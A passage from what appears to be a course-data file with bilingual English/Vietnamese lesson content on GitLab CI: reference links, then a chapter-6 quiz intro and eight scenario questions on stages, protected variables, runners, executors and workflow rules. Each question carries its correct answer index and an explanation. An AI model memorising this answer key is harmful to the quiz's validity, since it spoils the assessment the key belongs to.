<li>Log của lượt hỏng chỉ còn lại khi <code>artifacts:when: always</code>.</li>
<li>YAML đúng không thay được biến Protected, nhánh bảo vệ và người đọc diff.</li>
</ul>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax reference</span><span class="lc-sub">rules, workflow, default, artifacts và dependencies.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/pipelines/merge_request_pipelines/" target="_blank" rel="noopener">
  <span class="lc-ico">🔀</span>
  <span class="lc-body"><span class="lc-title">GitLab — Merge request pipelines</span><span class="lc-sub">Vì sao một job vắng mặt trong pipeline của MR.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/runner/" target="_blank" rel="noopener">
  <span class="lc-ico">🏃</span>
  <span class="lc-body"><span class="lc-title">GitLab Runner documentation</span><span class="lc-sub">Đăng ký runner và chọn executor.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/variables/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD variables</span><span class="lc-sub">Biến protected và masked.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Codecov — Security update (2021)</span><span class="lc-sub">Script tải về làm lộ bí mật CI.</span></span>
</a>
<a class="link-card" href="https://shellcheck.net/" target="_blank" rel="noopener">
  <span class="lc-ico">🐚</span>
  <span class="lc-body"><span class="lc-title">ShellCheck</span><span class="lc-sub">Soát lệnh shell trong job.</span></span>
</a>
</div>
`,
    },
    {
      title: "6.6 — Chapter 6 quiz|||6.6 — Kiểm tra Chương 6",
      slug: "jgc-6-6-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám câu tình huống về GitLab CI căn bản: stage mặc định, biến theo môi trường, default và after_script, tag và executor của runner, workflow:rules và changes.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 6 · Quiz 6.6 · GitLab CI fundamentals</span>
<h2>Before a GitLab job runs a single command, the file, the variables and the runner have already decided a lot</h2>
<p class="lead">Eight situations from Chapter 6, in lesson order. An intern can meet them in the first week: jobs running in an unexpected order, a secret that reaches the wrong branch, a green job over a dead app, a job pending all morning, a release that never starts.</p>
<div class="callout ok"><p>You have 12 minutes. Aim for 7 out of 8. Answer before reopening the lessons. Then read every explanation, including those for questions you got right, because each one says why a tempting option is wrong.</p></div>
<h3>Self-check before you start</h3>
<ul>
<li>I can say what order jobs run in from <code>stages</code>, and where a job with no <code>stage:</code> goes.</li>
<li>I can tell Protected (the variable is given only to protected branches and tags) from environment scope (it is given only to jobs naming that environment).</li>
<li>I can say what a job gets from <code>default</code>, which shell <code>after_script</code> uses, and whether its failure turns the job red.</li>
<li>I can work out which runner (the program that takes jobs) will accept a job from tags and protection, and what <code>image</code> does with the shell and Docker executors (ways of running a job).</li>
<li>I can predict how many pipelines (one run of the whole file) a push, a merge request (request to merge a branch) or a tag creates, and which jobs are in each.</li>
<li>I can say what <code>changes</code> compares with, and what <code>allow_failure</code> defaults to when <code>when: manual</code> is written inside <code>rules</code>.</li>
</ul>
<h3>Review the thread of the chapter</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">6.1</span><span class="lz-t">Change your habits</span><span class="lz-d">Stage order, automatic artifacts, project variables. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-1-neu-da-hoc-gha">Lesson 6.1</a>.</span></div>
<div class="lz-step"><span class="lz-k">6.2</span><span class="lz-t">Write a job</span><span class="lz-d">Image, default, the three script keys, CI Lint (configuration checker). <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">Lesson 6.2</a>.</span></div>
<div class="lz-step"><span class="lz-k">6.3</span><span class="lz-t">Find the machine</span><span class="lz-d">Scope, tags, protected runners, executors. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-3-runner">Lesson 6.3</a>.</span></div>
<div class="lz-step"><span class="lz-k">6.4</span><span class="lz-t">Decide when it runs</span><span class="lz-d"><code>workflow:rules</code>, <code>rules</code>, merge request pipelines. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-4-rules">Lesson 6.4</a>.</span></div>
<div class="lz-step"><span class="lz-k">6.5</span><span class="lz-t">Lab and project milestone</span><span class="lz-d">Broken code must give a red pipeline; one push, one pipeline. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-5-lab">Lab 6</a>.</span></div>
</div>
<p>One picture to keep in mind while answering. Think of a workshop with a job board at the door. A job passes four doors, and each door fails in its own way.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Door 1 · workflow:rules</span><span class="lz-v">Is there a pipeline at all? Symptom: two of them, or none.</span></div>
<div class="lz-layer"><span class="lz-k">Door 2 · rules and stages</span><span class="lz-v">Is the job in it, and when does it start? Symptom: missing, or too early.</span></div>
<div class="lz-layer"><span class="lz-k">Door 3 · tags and protected</span><span class="lz-v">Which runner takes it? Symptom: pending (waiting) with no log.</span></div>
<div class="lz-layer"><span class="lz-k">Door 4 · image, shell, exit code</span><span class="lz-v">What do the commands see and report? Symptom: false green or wrong red.</span></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — "the pipeline is green, so everything was checked".</strong> This is the idea most likely to cost points here. Green only describes the jobs that were created, and the exit codes that count. A job filtered out by <code>rules</code>, a failing line in <code>after_script</code>, or a pipeline that was never created shows no red at all. For each situation, first list which jobs exist, then ask whose exit code decides.</p></div>
<p>Questions often used on interns: "what is the difference between stages and needs?", "why is this job pending?", "why did one push create two pipelines?". Practise each answer aloud in two parts: what happens, then why. In your first week, the usual task is a red or stuck pipeline: open the file, follow every <code>include</code> (configuration pulled from elsewhere), then walk the four doors.</p>
<p>cuongthai.com does not use GitLab CI: GitHub Actions runs lint and type checks only, and deployment is a script started by hand. With one person and one VPS (a rented virtual server), that is enough. A <code>.gitlab-ci.yml</code> pays off when the code lives on GitLab, several people push, or a customer requires it. The question that carries over today: how many things does one push start?</p>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax reference</span><span class="lc-sub">After the quiz, reread stages, default, after_script, workflow and rules:changes.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/runner/" target="_blank" rel="noopener">
  <span class="lc-ico">🏃</span>
  <span class="lc-body"><span class="lc-title">GitLab Runner documentation</span><span class="lc-sub">Executors and their security notes, for the runner questions.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 6 · Kiểm tra 6.6 · GitLab CI căn bản</span>
<h2>Trước khi một job GitLab chạy lệnh đầu tiên, tệp, biến và runner đã quyết định rất nhiều thứ</h2>
<p class="lead">Tám tình huống của Chương 6, theo thứ tự bài. Intern (thực tập sinh) có thể gặp ngay tuần đầu: job chạy sai thứ tự mình tưởng, bí mật tới nhầm nhánh, job xanh trong khi app đã chết, job pending (đang chờ) cả buổi sáng, bản phát hành không bao giờ khởi động.</p>
<div class="callout ok"><p>Bạn có 12 phút. Hãy nhắm 7/8. Trả lời trước, chưa mở lại bài. Sau đó đọc hết phần giải thích, kể cả câu đã làm đúng, vì mỗi lời giải thích đều nói vì sao một phương án hấp dẫn lại sai.</p></div>
<h3>Tự kiểm trước khi làm</h3>
<ul>
<li>Tôi nói được các job chạy theo thứ tự nào dựa vào <code>stages</code> (danh sách chặng), và job không ghi <code>stage:</code> thì vào đâu.</li>
<li>Tôi phân biệt được Protected (biến chỉ cấp cho nhánh và tag được bảo vệ) với environment scope (phạm vi môi trường: chỉ cấp cho job khai đúng môi trường đó).</li>
<li>Tôi nói được job nhận gì từ <code>default</code> (mặc định chung), <code>after_script</code> chạy ở shell (trình đọc lệnh) nào, và nó hỏng thì job có đỏ không.</li>
<li>Tôi suy ra được runner (máy nhận việc) nào sẽ nhận một job từ tag (nhãn chọn) và việc bảo vệ, và <code>image</code> (ảnh container) có tác dụng gì với executor (cách thực thi) shell và Docker.</li>
<li>Tôi đoán được một lần push, một merge request (yêu cầu gộp nhánh) hay một tag sinh mấy pipeline (một lần chạy cả tệp), mỗi cái gồm job nào.</li>
<li>Tôi nói được <code>changes</code> so với mốc nào, và <code>allow_failure</code> (cho phép hỏng) mặc định ra sao khi <code>when: manual</code> (chờ bấm tay) viết trong <code>rules</code>.</li>
</ul>
<h3>Ôn lại mạch của chương</h3>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">6.1</span><span class="lz-t">Đổi thói quen</span><span class="lz-d">Thứ tự theo chặng, artifact (tệp kết quả) tự tải, biến của project. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-1-neu-da-hoc-gha">Bài 6.1</a>.</span></div>
<div class="lz-step"><span class="lz-k">6.2</span><span class="lz-t">Viết một job</span><span class="lz-d">Ảnh, default, ba khoá script, CI Lint (công cụ soát cấu hình). <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">Bài 6.2</a>.</span></div>
<div class="lz-step"><span class="lz-k">6.3</span><span class="lz-t">Tìm ra máy chạy</span><span class="lz-d">Phạm vi, tag, protected runner (runner được bảo vệ), executor. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-3-runner">Bài 6.3</a>.</span></div>
<div class="lz-step"><span class="lz-k">6.4</span><span class="lz-t">Quyết định khi nào chạy</span><span class="lz-d"><code>workflow:rules</code>, <code>rules</code>, pipeline của merge request. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-4-rules">Bài 6.4</a>.</span></div>
<div class="lz-step"><span class="lz-k">6.5</span><span class="lz-t">Lab và mốc dự án</span><span class="lz-d">Mã hỏng thì pipeline phải đỏ; một lần push, một pipeline. <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-5-lab">Lab 6</a>.</span></div>
</div>
<p>Một hình để giữ trong đầu khi làm bài. Hãy nghĩ tới xưởng có bảng phân công treo ở cửa. Một job phải đi qua bốn cửa, mỗi cửa hỏng theo một kiểu riêng.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Cửa 1 · workflow:rules</span><span class="lz-v">Có pipeline không? Triệu chứng: có hai cái, hoặc không có cái nào.</span></div>
<div class="lz-layer"><span class="lz-k">Cửa 2 · rules và stages</span><span class="lz-v">Job có mặt không, bắt đầu lúc nào? Triệu chứng: biến mất, hoặc chạy quá sớm.</span></div>
<div class="lz-layer"><span class="lz-k">Cửa 3 · tag và protected</span><span class="lz-v">Runner nào nhận? Triệu chứng: pending mà không có log.</span></div>
<div class="lz-layer"><span class="lz-k">Cửa 4 · image, shell, mã thoát</span><span class="lz-v">Lệnh thấy gì và báo về gì? Triệu chứng: xanh giả hoặc đỏ oan.</span></div>
</div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "pipeline xanh nghĩa là mọi thứ đã được kiểm".</strong> Đây là ý dễ làm mất điểm nhất ở bài này. Màu xanh chỉ nói về những job đã được tạo ra, và những mã thoát (con số lệnh trả về, 0 là thành công) được tính. Một job bị <code>rules</code> loại, một dòng hỏng trong <code>after_script</code>, hay một pipeline chưa từng được tạo đều không để lại dấu đỏ nào. Với mỗi tình huống, hãy liệt kê job nào tồn tại trước, rồi hỏi mã thoát của ai quyết định.</p></div>
<p>Câu hay dùng để hỏi intern: "stages khác needs (chạy ngay khi job nó cần đã xong) thế nào?", "vì sao job này cứ pending?", "vì sao push một lần ra hai pipeline?". Hãy tập trả lời thành tiếng mỗi câu trong hai ý: chuyện gì xảy ra, rồi vì sao. Tuần đầu ở dự án, việc thường được giao là một pipeline đỏ hoặc kẹt: mở tệp, lần theo mọi <code>include</code> (cấu hình kéo từ nơi khác vào), rồi đi lần lượt bốn cửa.</p>
<p>cuongthai.com không dùng GitLab CI: GitHub Actions chỉ chạy lint/typecheck (soát lỗi viết mã và kiểu), còn deploy (đưa bản mới lên chạy) là script bấm tay. Với một người và một VPS (máy chủ ảo thuê), như vậy là đủ. <code>.gitlab-ci.yml</code> đáng công khi mã nằm trên GitLab, nhiều người cùng đẩy, hoặc khách hàng yêu cầu. Câu hỏi mang theo được ngay hôm nay: một lần push khởi động bao nhiêu thứ?</p>
<a class="link-card" href="https://docs.gitlab.com/ci/yaml/" target="_blank" rel="noopener">
  <span class="lc-ico">📚</span>
  <span class="lc-body"><span class="lc-title">GitLab — CI/CD YAML syntax reference</span><span class="lc-sub">Làm xong thì đọc lại stages, default, after_script, workflow và rules:changes.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/runner/" target="_blank" rel="noopener">
  <span class="lc-ico">🏃</span>
  <span class="lc-body"><span class="lc-title">GitLab Runner documentation</span><span class="lc-sub">Các executor và lưu ý bảo mật, dành cho hai câu về runner.</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 720,
        "questions": [
          {
            "question": "A .gitlab-ci.yml declares no stages: key. Job compile has stage: build, job ship has stage: deploy, and jobs unit and lint name no stage. No job uses needs or rules, and runners are plentiful. In what order do they run?|||Một tệp .gitlab-ci.yml không khai khoá stages: (danh sách chặng). Job (công việc CI) compile ghi stage: build, job ship ghi stage: deploy, còn unit và lint không ghi chặng nào. Không job nào dùng needs hay rules, runner (máy nhận việc) dư thừa. Chúng chạy theo thứ tự nào?",
            "options": [
              "All four start together, since no stage order was ever declared|||Cả bốn chạy cùng lúc, vì chưa hề khai thứ tự chặng",
              "compile first, then unit with lint together, then ship|||compile trước, rồi unit và lint cùng lúc, rồi ship",
              "One by one, in the order the jobs appear inside the file|||Lần lượt từng job, theo thứ tự chúng được viết trong tệp",
              "unit with lint first, because jobs without a stage go to .pre|||unit và lint trước, vì job không ghi chặng thì vào .pre"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "Without stages: GitLab uses .pre, build, test, deploy, .post, and a job without stage: goes to test. So the order is build, test (two jobs side by side), deploy. \"All together\" is tempting after GitHub Actions, where jobs without needs run in parallel; in GitLab the stage still orders them.|||Không khai stages: thì GitLab dùng .pre, build, test, deploy, .post, và job không ghi stage: vào test. Vậy thứ tự là build, rồi test (hai job song song), rồi deploy. \"Cả bốn cùng lúc\" dễ chọn nếu bạn quen GitHub Actions, nơi job không có needs chạy song song; ở GitLab thì chặng vẫn xếp thứ tự."
          },
          {
            "question": "DB_PASSWORD is a CI/CD variable with environment scope production and Protected switched off. No protected environment is configured. A developer pushes branch feat/x and adds a job there containing environment: production. Does that job receive the password?|||DB_PASSWORD là biến CI/CD (đặt trên giao diện GitLab) có environment scope (phạm vi môi trường) là production và KHÔNG bật Protected (chỉ cấp cho nhánh được bảo vệ). Project không cấu hình protected environment (môi trường được bảo vệ). Một lập trình viên đẩy nhánh feat/x, trong đó thêm một job có environment: production. Job đó có nhận mật khẩu không?",
            "options": [
              "No, the scope only releases it to jobs running on the main branch|||Không, scope chỉ đưa biến cho job chạy trên nhánh main",
              "No, a variable reaches a job only after the YAML file declares it|||Không, biến chỉ tới job khi tệp YAML có khai tên nó",
              "Only if that developer also holds the Maintainer role on it|||Chỉ khi người đó đang giữ vai trò Maintainer của project",
              "Yes, the scope matches the job text; the branch is not checked|||Có, scope khớp với dòng khai trong job, không xét nhánh"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "Environment scope only matches the environment: the job declares, and anyone who can edit the file on a branch can declare it. To keep the secret away from feat/x, switch Protected on and protect the right branches. \"Only on main\" is the tempting mistake: scope knows nothing about branches. Unlike GitHub secrets, project variables need no declaration in the file.|||Environment scope chỉ so với dòng environment: mà job khai, và ai sửa được tệp trên một nhánh thì tự khai được. Muốn feat/x không lấy được bí mật, phải bật Protected và bảo vệ đúng nhánh. \"Chỉ trên main\" là chỗ nhầm hấp dẫn nhất: scope không biết gì về nhánh. Khác bí mật bên GitHub, biến của project không cần khai trong tệp."
          },
          {
            "question": "The file has default: before_script: [npm ci], no cache and no node_modules artifact, on a Docker runner. Job lint then adds its own before_script: [node --version] with script: [npx --no-install eslint .] and turns red: eslint is not found. What is the right fix?|||Tệp có default: before_script: [npm ci], không cache, không artifact (tệp kết quả giữ lại) node_modules, chạy trên runner Docker. Sau đó job lint thêm before_script: [node --version] của riêng nó, script: [npx --no-install eslint .] và bị đỏ vì không tìm thấy eslint. Sửa đúng thế nào?",
            "options": [
              "Put npm ci back into lint, since its own list replaced the default one|||Đưa npm ci lại vào lint, vì danh sách riêng đã thay bản mặc định",
              "Declare image: node:22 on lint so it takes the default setup again|||Khai image: node:22 cho lint để nó nhận lại phần chuẩn bị chung",
              "Add inherit: default: true so both before_script lists get joined|||Thêm inherit: default: true để hai danh sách before_script được nối",
              "Declare a stages list so lint starts after an earlier job installed|||Khai stages để lint chạy sau một job trước đó đã cài sẵn gói"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "default is not merged: a job that declares before_script replaces the whole list, so npm ci never ran. Write it again in the job, or pull it in with !reference. inherit: default: true is the tempting option, but it is already the behaviour and joins no lists. An image only chooses the environment and brings no before_script back.|||default không được trộn: job đã khai before_script thì thay cả danh sách, nên npm ci không hề chạy. Hãy viết lại nó trong job, hoặc chèn bằng !reference. inherit: default: true là phương án hấp dẫn, nhưng đó vốn đã là mặc định và không nối danh sách nào. Còn image chỉ chọn môi trường chạy, không kéo before_script nào về."
          },
          {
            "question": "Job deploy has script: [./ci/deploy.sh] and after_script: [./ci/health.sh]. deploy.sh exits 0, health.sh finds the app down and exits 1. A later stage holds job announce with default settings. What happens?|||Job deploy có script: [./ci/deploy.sh] và after_script: [./ci/health.sh]. deploy.sh thoát mã 0, còn health.sh thấy app đã chết và thoát mã 1. Chặng sau có job announce để mặc định. Chuyện gì xảy ra?",
            "options": [
              "deploy turns red and announce is skipped because a command failed|||deploy đỏ và announce bị bỏ qua vì đã có một lệnh hỏng",
              "deploy shows a warning, and announce waits for a manual click|||deploy hiện cảnh báo, còn announce chờ người bấm tay",
              "deploy stays green and announce runs; the check belongs in script|||deploy vẫn xanh và announce chạy; phép kiểm phải nằm ở script",
              "deploy is retried from the start until health.sh returns zero|||deploy được chạy lại từ đầu cho tới khi health.sh trả về 0"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "after_script runs in a separate shell and its exit code does not change the job result. The job is green although the app is down. Put the health check at the end of script (or in its own job) so a failure is visible. Expecting a red job is the tempting answer because the same line in script would indeed turn it red.|||after_script chạy trong shell riêng, mã thoát của nó không đổi kết quả job. Job xanh dù app đã chết. Đặt phép kiểm ở cuối script (hoặc thành job riêng) để thất bại được nhìn thấy. \"deploy đỏ\" hấp dẫn vì cùng dòng lệnh đó nằm trong script thì job đỏ thật."
          },
          {
            "question": "A project can use only three online runners. A has tags docker, linux. B has tags linux, deploy and is protected. C has tag linux and runs untagged jobs. A job with tags: [linux, deploy] is created on the unprotected branch feat/x. What happens?|||Một project chỉ dùng được ba runner đang online. A có tag (nhãn chọn máy) docker, linux. B có tag linux, deploy và là protected runner (chỉ nhận job của nhánh/tag được bảo vệ). C có tag linux và nhận job không tag. Một job có tags: [linux, deploy] sinh ra trên nhánh feat/x không được bảo vệ. Chuyện gì xảy ra?",
            "options": [
              "C takes it, because it has linux and accepts jobs without any tag|||C nhận, vì nó có linux và còn nhận cả job không tag",
              "A takes it, because A shares the linux tag and is not protected|||A nhận, vì A có chung tag linux và không bị bảo vệ",
              "B takes it, because matching tags count more than branch protection|||B nhận, vì khớp đủ tag thì được ưu tiên hơn việc bảo vệ nhánh",
              "It stays pending: the one runner with both tags refuses this branch|||Nó đứng pending: runner duy nhất đủ hai tag không nhận nhánh này"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "A runner must have every tag the job lists, so A and C are out (no deploy). B has both but is protected and feat/x is not. The job waits as pending, with no log. C is tempting, but \"runs untagged jobs\" only matters for jobs without tags. Do not remove the tag to unblock it; here the runner is protecting deployment exactly as intended.|||Runner phải có ĐỦ mọi tag job nêu, nên A và C bị loại (thiếu deploy). B đủ tag nhưng là protected, còn feat/x không được bảo vệ. Job đứng ở pending (chờ), không có log. Chọn C là nhầm vì \"nhận job không tag\" chỉ có ý nghĩa với job không khai tag. Đừng gỡ tag cho hết kẹt: ở đây runner đang giữ cửa deploy đúng ý đồ."
          },
          {
            "question": "A job declares image: node:22. It is picked up by an old runner registered with the shell executor, and node --version in the log prints a v18 release. What explains it?|||Một job khai image: node:22 (ảnh container). Nó được một runner cũ đăng ký bằng executor (cách thực thi) shell nhận, và node --version trong log in ra một bản v18. Giải thích nào đúng?",
            "options": [
              "The runner kept an older node:22 image because of its pull policy|||Runner giữ bản node:22 cũ do pull_policy (luật kéo ảnh) của nó",
              "Shell runs on the host itself, so image is ignored and its Node is used|||Shell chạy thẳng trên máy nên image bị bỏ qua, dùng Node của máy",
              "The job inherited an older image from default, which wins over the job|||Job nhận ảnh cũ hơn từ default, vốn được ưu tiên hơn ảnh của job",
              "The helper container ran the script with its own bundled Node version|||Container phụ (helper) đã chạy script bằng Node đi kèm của nó"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "With the shell executor the commands run directly on the runner machine; image has no effect, so you get whatever Node is installed there. Send the job to a docker runner by tag. The pull-policy answer is tempting, but there is no image at all here, and a node:22 image would not contain Node 18.|||Với executor shell, lệnh chạy thẳng trên máy cài runner; image không có tác dụng, nên bạn gặp đúng bản Node cài trên máy đó. Hãy dùng tag để đưa job sang runner docker. Đáp án pull_policy dễ chọn, nhưng ở đây không hề có ảnh nào, và ảnh node:22 cũng không chứa Node 18."
          },
          {
            "question": "workflow:rules has three rules: (1) if the source is merge_request_event; (2) if $CI_COMMIT_BRANCH && $CI_OPEN_MERGE_REQUESTS, when: never; (3) if $CI_COMMIT_BRANCH. Job release has rules: if: $CI_COMMIT_TAG. You push tag v2.0.0. What happens?|||workflow:rules (luật tạo pipeline) có ba luật: (1) nếu nguồn là merge_request_event; (2) nếu $CI_COMMIT_BRANCH && $CI_OPEN_MERGE_REQUESTS thì when: never; (3) nếu $CI_COMMIT_BRANCH. Job release có rules: if: $CI_COMMIT_TAG. Bạn đẩy tag v2.0.0. Chuyện gì xảy ra?",
            "options": [
              "A pipeline holding release alone, since the job rule matches the tag|||Một pipeline chỉ gồm release, vì luật của job khớp với tag",
              "A pipeline appears, and release waits in it as a pending job|||Có pipeline, và release nằm trong đó ở trạng thái pending",
              "No pipeline at all: a tag has no branch, so no workflow rule matches|||Không có pipeline: tag không có nhánh nên không luật workflow nào khớp",
              "A branch pipeline for main runs release against the tagged commit|||Pipeline nhánh main chạy release trên commit được gắn tag"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "workflow:rules is decided first. A tag pipeline has no CI_COMMIT_BRANCH and is not a merge request, so nothing matches and no pipeline is created: no red mark, just no release. Add - if: $CI_COMMIT_TAG to workflow. Trusting the job rule is the tempting mistake; job rules are never read when the pipeline does not exist.|||workflow:rules được xét trước. Pipeline của tag không có CI_COMMIT_BRANCH và không phải merge request (yêu cầu gộp nhánh), nên không luật nào khớp và không có pipeline: không đỏ, chỉ là không ai phát hành. Thêm - if: $CI_COMMIT_TAG vào workflow. Tin vào luật của job là chỗ nhầm hấp dẫn nhất: pipeline không tồn tại thì luật của job không bao giờ được đọc."
          },
          {
            "question": "No merge request and no workflow key. Job lint has no rules; job smoke has rules: changes: [src/**/*]. On an existing branch, push 1 breaks code in src/ and smoke turns red. Push 2 edits only README.md. What does the second pipeline show if lint passes?|||Không có merge request, tệp không có workflow. Job lint không có rules; job smoke (kiểm khói: bật app gọi thử) có rules: changes: [src/**/*]. Trên một nhánh đã có sẵn, lần push 1 làm hỏng mã trong src/ và smoke đỏ. Lần push 2 chỉ sửa README.md. Nếu lint đạt, pipeline thứ hai cho thấy gì?",
            "options": [
              "Green with lint only: smoke is absent while the broken code remains|||Xanh, chỉ có lint: smoke vắng mặt dù mã hỏng vẫn còn trên nhánh",
              "Red again, since smoke reruns until the earlier failure is fixed|||Đỏ tiếp, vì smoke được chạy lại cho tới khi lỗi cũ được sửa",
              "Smoke appears, because changes compares the branch with main|||Có smoke, vì changes so nhánh này với nhánh main",
              "Smoke appears as skipped and marks the whole pipeline as failed|||smoke hiện là skipped và làm cả pipeline bị tính là hỏng"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "In a branch pipeline, changes looks at what this push brought. Only README.md changed, so smoke is not added and GitLab does not remember the earlier red job. The result is a false green. Comparing with main is the tempting answer: that is what a merge request pipeline does (comparison with the target branch), or compare_to if you set it.|||Ở pipeline nhánh, changes chỉ xét những gì lần push này mang tới. Chỉ README.md đổi nên smoke không được thêm, và GitLab không \"nhớ\" job đỏ lần trước. Đó là xanh giả. \"So với main\" là phương án dễ chọn: đó là cách của pipeline merge request (so với nhánh đích), hoặc của compare_to khi bạn đặt."
          }
        ]
      },
    },
  ],
};
